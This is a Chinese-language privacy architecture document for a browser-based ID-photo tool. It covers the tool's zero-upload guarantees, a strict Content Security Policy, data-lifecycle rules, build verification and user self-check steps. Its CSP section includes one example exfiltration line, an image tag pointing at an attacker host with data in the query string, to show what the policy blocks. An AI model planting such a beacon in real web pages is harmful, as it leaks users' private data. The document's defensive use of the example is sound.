# 隐私保护与可验证零上传设计（PRIVACY）

> 状态：阶段 3 架构文档 ｜ 适用产品：**改个照 / GaiGeZhao**

## 1. 三项承诺的严格定义（禁止混用）

1. **零安装（Zero-Install）**：普通用户通过浏览器直接访问即可使用，无需下载客户端或安装浏览器扩展。
2. **零上传（Zero-Upload）**：用户选择的原始图片、裁剪后的像素数据、背景处理中间结果、最终导出文件及文件名变量（如证件号），**全程在用户设备浏览器内存中处理，绝不通过任何网络请求发送到远端服务器**。
3. **离线可用（Offline-Capable）**：页面静态资源加载完成后，用户断开网络仍可完整执行导入、裁剪、换底、编码、检查与导出。（MVP 阶段保证“加载后断网可用”；是否增加 Service Worker 持久离线缓存，在确保不干扰版本更新的前提下作为可选增强。）

---

## 2. 本地数据流与信任边界

```mermaid
flowchart TB
  subgraph Device["用户本地设备（信任边界内）"]
    F["本地相册/文件 (File API)"] --> M["浏览器内存 (ArrayBuffer / ImageBitmap)"]
    M --> C["Canvas 2D / 纯 TS 算法"]
    C --> B["导出 Blob (ObjectURL)"]
    B --> S["用户本地保存"]
  end

  subgraph Network["远端网络（只读静态分发，不接收用户数据）"]
    H["静态托管 (Cloudflare / EdgeOne / GitHub Pages)"] -. "仅下发 HTML/JS/CSS/规则JSON" .-> Device
  end
```

### 诚实的信任假设（不宣称“绝对安全”）
仅使用 Canvas 或纯前端代码本身并不自动等于“绝对隐私安全”。本项目的零上传保证建立在以下明确前提之上：
1. **浏览器与操作系统可信**：假设用户使用的浏览器、操作系统及已安装的第三方浏览器扩展未窃取页面内存或文件输入。
2. **托管产物与开源源码一致**：用户实际访问的静态站点由托管平台下发，需通过下述构建可追溯机制核验线上代码与 GitHub 开源源码一致。
3. **微信/第三方内置浏览器例外提醒**：若用户通过微信内置浏览器使用并长按保存图片，微信客户端本身的行为超出网页控制范围；页面将提示对隐私敏感或需精确字节的用户在系统浏览器中打开。

---

## 3. 可验证的零上传技术防线

### 3.1 严格内容安全策略（CSP）
生产站点同时通过静态托管响应头（`_headers` / 平台规则）与 HTML `<meta http-equiv="Content-Security-Policy">` 下发严格 CSP：

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; font-src 'self'; connect-src 'none'; media-src 'none'; object-src 'none'; frame-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none';
```

关键约束说明：
- `connect-src 'none'`：浏览器内核层直接阻断所有 `fetch`、`XMLHttpRequest`、`WebSocket`、`EventSource` 与 `navigator.sendBeacon` 请求（连同域都不允许！）。
- `form-action 'none'`：阻断任何表单提交外传。
- `img-src 'self' blob: data:`：阻断通过构造 `<img src="https://attacker.com/?data=...">` 渗出数据。
- **全部资源自主托管**：不引用 Google Fonts、第三方 CDN JS、第三方统计（百度统计/GA/Clarity/Umeng）或任何广告脚本。

### 3.2 临时数据生命周期管理
- 原始 `File` 解码为 `ImageBitmap` 后，处理完成或更换图片时立即调用 `bitmap.close()` 释放显存/内存。
- 预览与下载创建的 `URL.createObjectURL(blob)` 在组件卸载或重新生成时立即调用 `URL.revokeObjectURL(url)`。
- **不向 `localStorage` / `sessionStorage` / `IndexedDB` / `Cookie` 写入任何用户图片或证件号信息**（仅允许存非敏感 UI 偏好，如上次浏览的考试分类，也可完全不存）。
- 关闭或刷新标签页后，所有图片数据随页面进程彻底销毁。

### 3.3 构建产物与开源代码一致性
- 通过 GitHub Actions 公开工作流执行 `npm ci && npm run build`，在每个 GitHub Release 附带 `dist` 文件的 `SHA256SUMS.txt` 清单与对应的 Git Commit SHA。
- 站点页脚展示当前构建的 Commit SHA 与版本号，用户可下载源码本地 `npm run build` 对比核心 JS bundle 哈希，或直接本地/自托管运行。

---

## 4. 面向普通用户的零上传自检指南（将发布在 `/privacy` 页）

1. **断网实测法（最简单）**：打开「改个照」页面并选好考试规格 → 手机开启飞行模式或电脑断开 Wi-Fi → 导入照片、调整、检查并保存导出。全程正常完成即证明不依赖任何远端服务器。
2. **开发者工具审计法**：桌面浏览器按 `F12` 打开 Network（网络）面板并清空记录 → 执行导入、换底、压缩、导出 → 观察网络面板请求数保持为 `0`（仅可能出现浏览器本地 `blob:` 内存地址，无任何 `http/https` 外发请求）。
